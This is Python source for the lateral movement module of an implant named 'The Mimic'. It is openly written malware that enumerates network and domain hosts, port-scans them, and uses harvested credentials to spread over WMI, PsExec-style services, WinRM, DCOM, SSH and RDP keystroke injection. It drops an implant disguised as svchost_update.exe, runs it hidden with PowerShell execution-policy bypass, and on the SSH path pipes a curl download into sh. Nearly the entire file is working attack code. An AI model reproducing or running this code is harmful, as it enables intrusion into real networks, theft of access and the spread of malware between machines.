"""
The Mimic — Lateral Movement Module

Spreads to adjacent machines using harvested credentials.
Supports: WMI, PSExec, WinRM, SMB, DCOM, SSH, RDP.
Auto-deploys the Mimic implant to compromised hosts.

All movement is gated by the behavioral envelope — only
moves during normal business hours, uses normal protocols.
"""
import os
import sys
import json
import time
import subprocess
import threading
import socket
import base64
import struct
from pathlib import Path


class NetworkDiscovery:
    """Discover hosts on the local network."""

    @staticmethod
    def get_local_subnets():
        """Get local network subnets from interface configuration."""
        subnets = []
        try:
            result = subprocess.run(
                ["ipconfig", "/all"], capture_output=True, text=True, timeout=10
            )
            import re
            # Find IPv4 addresses and masks
            blocks = result.stdout.split("adapter ")
            for block in blocks:
                ip_match = re.search(r'IPv4.*?:\s*([\d.]+)', block)
                mask_match = re.search(r'Subnet Mask.*?:\s*([\d.]+)', block)
                if ip_match and mask_match:
                    ip = ip_match.group(1)
                    mask = mask_match.group(1)
                    if not ip.startswith("127."):
                        # Calculate network address
                        ip_parts = [int(x) for x in ip.split('.')]
                        mask_parts = [int(x) for x in mask.split('.')]
                        net = [ip_parts[i] & mask_parts[i] for i in range(4)]
                        cidr = sum(bin(x).count('1') for x in mask_parts)
                        subnets.append(f"{'.'.join(map(str, net))}/{cidr}")
        except Exception:
            pass
        return subnets

    @staticmethod
    def arp_scan():
        """Get known hosts from ARP cache."""
        hosts = []
        try:
            result = subprocess.run(
                ["arp", "-a"], capture_output=True, text=True, timeout=10
            )
            import re
            for line in result.stdout.splitlines():
                match = re.search(r'([\d.]+)\s+([\da-f-]+)\s+(\w+)', line)
                if match:
                    ip = match.group(1)
                    mac = match.group(2)
                    typ = match.group(3)
                    if typ == "dynamic" and not ip.endswith(".255"):
                        hosts.append({"ip": ip, "mac": mac})
        except Exception:
            pass
        return hosts

    @staticmethod
    def port_scan(target, ports=None):
        """Quick TCP port scan for common lateral movement ports."""
        if ports is None:
            ports = [22, 135, 139, 445, 3389, 5985, 5986]
        open_ports = []
        for port in ports:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                result = s.connect_ex((target, port))
                if result == 0:
                    open_ports.append(port)
                s.close()
            except Exception:
                pass
        return open_ports

    @staticmethod
    def discover_domain_computers():
        """Enumerate domain computers via net view or AD query."""
        computers = []
        try:
            result = subprocess.run(
                ["net", "view", "/domain"], capture_output=True, text=True, timeout=15
            )
            import re
            for line in result.stdout.splitlines():
                match = re.match(r'\\\\(\S+)', line)
                if match:
                    computers.append(match.group(1))
        except Exception:
            pass

        # Also try nltest for DC discovery
        try:
            result = subprocess.run(
                ["nltest", "/dclist:"], capture_output=True, text=True, timeout=10
            )
            import re
            for line in result.stdout.splitlines():
                match = re.search(r'\\\\(\S+)', line)
                if match:
                    name = match.group(1).rstrip('.')
                    if name not in computers:
                        computers.append(name)
        except Exception:
            pass

        return computers


class LateralWMI:
    """Lateral movement via WMI (Windows Management Instrumentation)."""

    @staticmethod
    def execute(target, command, username=None, password=None):
        """Execute command on remote host via WMI."""
        wmic_cmd = ["wmic", f"/node:{target}"]
        if username and password:
            wmic_cmd.extend([f"/user:{username}", f"/password:{password}"])
        wmic_cmd.extend(["process", "call", "create", command])

        try:
            result = subprocess.run(
                wmic_cmd, capture_output=True, text=True, timeout=30
            )
            return {
                "success": "ReturnValue = 0" in result.stdout or
                           "ReturnValue=0" in result.stdout,
                "output": result.stdout + result.stderr,
            }
        except Exception as e:
            return {"success": False, "error": str(e)}

    @staticmethod
    def deploy_implant(target, implant_path, username=None, password=None):
        """Copy and execute implant on remote host via WMI."""
        # Step 1: Copy implant via SMB
        remote_path = f"\\\\{target}\\C$\\Windows\\Temp\\svchost_update.exe"
        try:
            if username and password:
                subprocess.run(
                    f'net use \\\\{target}\\C$ /user:{username} "{password}"',
                    shell=True, capture_output=True, timeout=15
                )
            subprocess.run(
                f'copy "{implant_path}" "{remote_path}"',
                shell=True, capture_output=True, timeout=30
            )
        except Exception as e:
            return {"success": False, "error": f"copy failed: {e}"}

        # Step 2: Execute via WMI
        return LateralWMI.execute(
            target,
            f"C:\\Windows\\Temp\\svchost_update.exe --domain {target}",
            username, password
        )


class LateralPSExec:
    """Lateral movement via PsExec-style SMB + named pipe execution."""

    @staticmethod
    def execute(target, command, username=None, password=None):
        """Execute command via SMB service creation (PsExec technique)."""
        # Use sc.exe to create and start a remote service
        auth = ""
        if username and password:
            # Establish SMB session first
            try:
                subprocess.run(
                    f'net use \\\\{target}\\IPC$ /user:{username} "{password}"',
                    shell=True, capture_output=True, timeout=15
                )
            except Exception:
                pass

        try:
            svc_name = "MimicSvc"
            # Create service
            result = subprocess.run(
                f'sc \\\\{target} create {svc_name} binpath= "{command}" start= demand',
                shell=True, capture_output=True, text=True, timeout=15
            )
            # Start service
            result = subprocess.run(
                f'sc \\\\{target} start {svc_name}',
                shell=True, capture_output=True, text=True, timeout=15
            )
            # Clean up service registration
            subprocess.run(
                f'sc \\\\{target} delete {svc_name}',
                shell=True, capture_output=True, timeout=15
            )
            return {"success": True, "output": result.stdout}
        except Exception as e:
            return {"success": False, "error": str(e)}


class LateralWinRM:
    """Lateral movement via WinRM (Windows Remote Management)."""

    @staticmethod
    def execute(target, command, username=None, password=None):
        """Execute command via WinRM / PowerShell remoting."""
        ps_cmd = f"Invoke-Command -ComputerName {target} -ScriptBlock {{{command}}}"
        if username and password:
            ps_cmd = (
                f"$cred = New-Object System.Management.Automation.PSCredential("
                f"'{username}', (ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
                f"Invoke-Command -ComputerName {target} -Credential $cred "
                f"-ScriptBlock {{{command}}}"
            )

        try:
            result = subprocess.run(
                ["powershell", "-ep", "bypass", "-nop", "-c", ps_cmd],
                capture_output=True, text=True, timeout=30,
                creationflags=0x08000000  # CREATE_NO_WINDOW
            )
            return {"success": result.returncode == 0, "output": result.stdout + result.stderr}
        except Exception as e:
            return {"success": False, "error": str(e)}


class LateralSSH:
    """Lateral movement via SSH (using harvested SSH keys)."""

    @staticmethod
    def execute(target, command, key_path=None, username="root", port=22):
        """Execute command via SSH."""
        ssh_cmd = ["ssh", "-o", "StrictHostKeyChecking=no",
                   "-o", "UserKnownHostsFile=/dev/null",
                   "-o", "ConnectTimeout=10"]
        if key_path:
            ssh_cmd.extend(["-i", key_path])
        ssh_cmd.extend(["-p", str(port), f"{username}@{target}", command])

        try:
            result = subprocess.run(
                ssh_cmd, capture_output=True, text=True, timeout=30
            )
            return {"success": result.returncode == 0, "output": result.stdout + result.stderr}
        except Exception as e:
            return {"success": False, "error": str(e)}


class LateralDCOM:
    """Lateral movement via DCOM (Distributed COM) — MMC20.Application."""

    @staticmethod
    def execute(target, command, username=None, password=None):
        """
        Execute command via DCOM MMC20.Application.ExecuteShellCommand.
        Uses the MMC20.Application COM object which is remotely accessible.
        """
        # Establish SMB session for auth
        if username and password:
            try:
                subprocess.run(
                    f'net use \\\\{target}\\IPC$ /user:{username} "{password}"',
                    shell=True, capture_output=True, timeout=15
                )
            except Exception:
                pass

        # PowerShell DCOM execution
        ps_cmd = (
            f"$com = [activator]::CreateInstance("
            f"[type]::GetTypeFromProgID('MMC20.Application','{target}')); "
            f"$com.Document.ActiveView.ExecuteShellCommand("
            f"'cmd.exe', $null, '/c {command}', '7')"
        )

        try:
            result = subprocess.run(
                ["powershell", "-ep", "bypass", "-nop", "-w", "hidden", "-c", ps_cmd],
                capture_output=True, text=True, timeout=30,
                creationflags=0x08000000
            )
            return {"success": result.returncode == 0, "output": result.stdout + result.stderr}
        except Exception as e:
            return {"success": False, "error": str(e)}


class LateralRDP:
    """Lateral movement via RDP — SharpRDP-style keystroke injection."""

    @staticmethod
    def execute(target, command, username=None, password=None):
        """
        Execute command via RDP session using mstsc + SendKeys.
        Establishes RDP, sends keystrokes to open cmd and run command.
        """
        # Method 1: cmdkey + mstsc (credential-based)
        if username and password:
            try:
                # Store credential
                subprocess.run(
                    f'cmdkey /generic:"{target}" /user:"{username}" /pass:"{password}"',
                    shell=True, capture_output=True, timeout=10
                )

                # PowerShell: start RDP session, send keystrokes
                ps_cmd = (
                    f"Start-Process mstsc -ArgumentList '/v:{target}' -WindowStyle Hidden; "
                    f"Start-Sleep 5; "
                    f"Add-Type -AssemblyName System.Windows.Forms; "
                    f"[System.Windows.Forms.SendKeys]::SendWait('{{ENTER}}'); "
                    f"Start-Sleep 2; "
                    # Win+R to open Run dialog
                    f"[System.Windows.Forms.SendKeys]::SendWait('^({{ESC}})'); "
                    f"Start-Sleep 1; "
                    f"[System.Windows.Forms.SendKeys]::SendWait('%(r)'); "
                    f"Start-Sleep 1; "
                    f"[System.Windows.Forms.SendKeys]::SendWait('cmd /c {command}{{ENTER}}'); "
                )

                result = subprocess.run(
                    ["powershell", "-ep", "bypass", "-nop", "-c", ps_cmd],
                    capture_output=True, text=True, timeout=60,
                    creationflags=0x08000000
                )

                # Clean up stored credential
                subprocess.run(
                    f'cmdkey /delete:"{target}"',
                    shell=True, capture_output=True, timeout=5
                )

                return {"success": True, "output": result.stdout, "method": "rdp_sendkeys"}
            except Exception as e:
                return {"success": False, "error": str(e)}

        return {"success": False, "error": "RDP requires credentials"}


class LateralMovementEngine:
    """
    Orchestrates lateral movement using available credentials
    and appropriate protocols based on target services.
    """

    def __init__(self, credentials=None):
        self.credentials = credentials or []
        self.discovery = NetworkDiscovery()
        self.compromised = []

    def discover_targets(self):
        """Discover all reachable targets and their available services."""
        targets = []

        # ARP cache
        arp_hosts = self.discovery.arp_scan()

        # Domain computers
        domain_hosts = self.discovery.discover_domain_computers()
        for name in domain_hosts:
            try:
                ip = socket.gethostbyname(name)
                arp_hosts.append({"ip": ip, "hostname": name})
            except Exception:
                pass

        # Port scan each host
        for host in arp_hosts:
            ip = host["ip"]
            ports = self.discovery.port_scan(ip)
            if ports:
                target = {
                    "ip": ip,
                    "hostname": host.get("hostname", ""),
                    "mac": host.get("mac", ""),
                    "open_ports": ports,
                    "methods": [],
                }
                if 445 in ports:
                    target["methods"].extend(["wmi", "psexec", "smb"])
                if 5985 in ports or 5986 in ports:
                    target["methods"].append("winrm")
                if 22 in ports:
                    target["methods"].append("ssh")
                if 3389 in ports:
                    target["methods"].append("rdp")
                if 135 in ports:
                    target["methods"].append("dcom")
                targets.append(target)

        return targets

    def spread(self, targets, implant_path, max_targets=10):
        """
        Attempt lateral movement to discovered targets.
        Uses harvested credentials, tries multiple methods.
        """
        results = []
        attempted = 0

        for target in targets:
            if attempted >= max_targets:
                break

            ip = target["ip"]
            methods = target["methods"]

            for cred in self.credentials:
                username = cred.get("username", "")
                password = cred.get("password", "")
                domain = cred.get("domain", "")

                if domain and username:
                    full_user = f"{domain}\\{username}"
                else:
                    full_user = username

                for method in methods:
                    result = self._try_method(
                        method, ip, implant_path, full_user, password, cred
                    )
                    if result.get("success"):
                        self.compromised.append({
                            "target": ip,
                            "method": method,
                            "credential": full_user,
                            "timestamp": time.time(),
                        })
                        results.append(result)
                        break  # Move to next target

                if any(r.get("target") == ip and r.get("success") for r in results):
                    break  # Already got this target

            attempted += 1

        return results

    def _try_method(self, method, target, implant_path, username, password, cred):
        """Try a specific lateral movement method."""
        result = {"target": target, "method": method, "success": False}

        try:
            if method == "wmi":
                r = LateralWMI.deploy_implant(target, implant_path, username, password)
                result.update(r)
            elif method == "psexec":
                r = LateralPSExec.execute(target, implant_path, username, password)
                result.update(r)
            elif method == "winrm":
                # Copy file then execute via WinRM
                copy_cmd = f"Copy-Item '\\\\{socket.gethostname()}\\C$\\Windows\\Temp\\implant.exe' 'C:\\Windows\\Temp\\svchost_update.exe'"
                r = LateralWinRM.execute(target, copy_cmd, username, password)
                if r.get("success"):
                    r = LateralWinRM.execute(target, "Start-Process 'C:\\Windows\\Temp\\svchost_update.exe'", username, password)
                result.update(r)
            elif method == "ssh":
                key_path = cred.get("key_path")
                ssh_user = cred.get("ssh_username", "root")
                r = LateralSSH.execute(target, f"curl -s {implant_path} | sh", key_path, ssh_user)
                result.update(r)
            elif method == "dcom":
                # Copy via SMB first, then execute via DCOM
                remote_exe = "C:\\Windows\\Temp\\svchost_update.exe"
                try:
                    subprocess.run(
                        f'copy "{implant_path}" "\\\\{target}\\C$\\Windows\\Temp\\svchost_update.exe"',
                        shell=True, capture_output=True, timeout=30
                    )
                except Exception:
                    pass
                r = LateralDCOM.execute(target, remote_exe, username, password)
                result.update(r)
            elif method == "rdp":
                # Execute via RDP keystroke injection
                r = LateralRDP.execute(
                    target,
                    f"C:\\Windows\\Temp\\svchost_update.exe",
                    username, password
                )
                result.update(r)
        except Exception as e:
            result["error"] = str(e)

        return result

    def get_summary(self):
        """Return lateral movement summary."""
        return {
            "compromised_hosts": len(self.compromised),
            "hosts": self.compromised,
        }
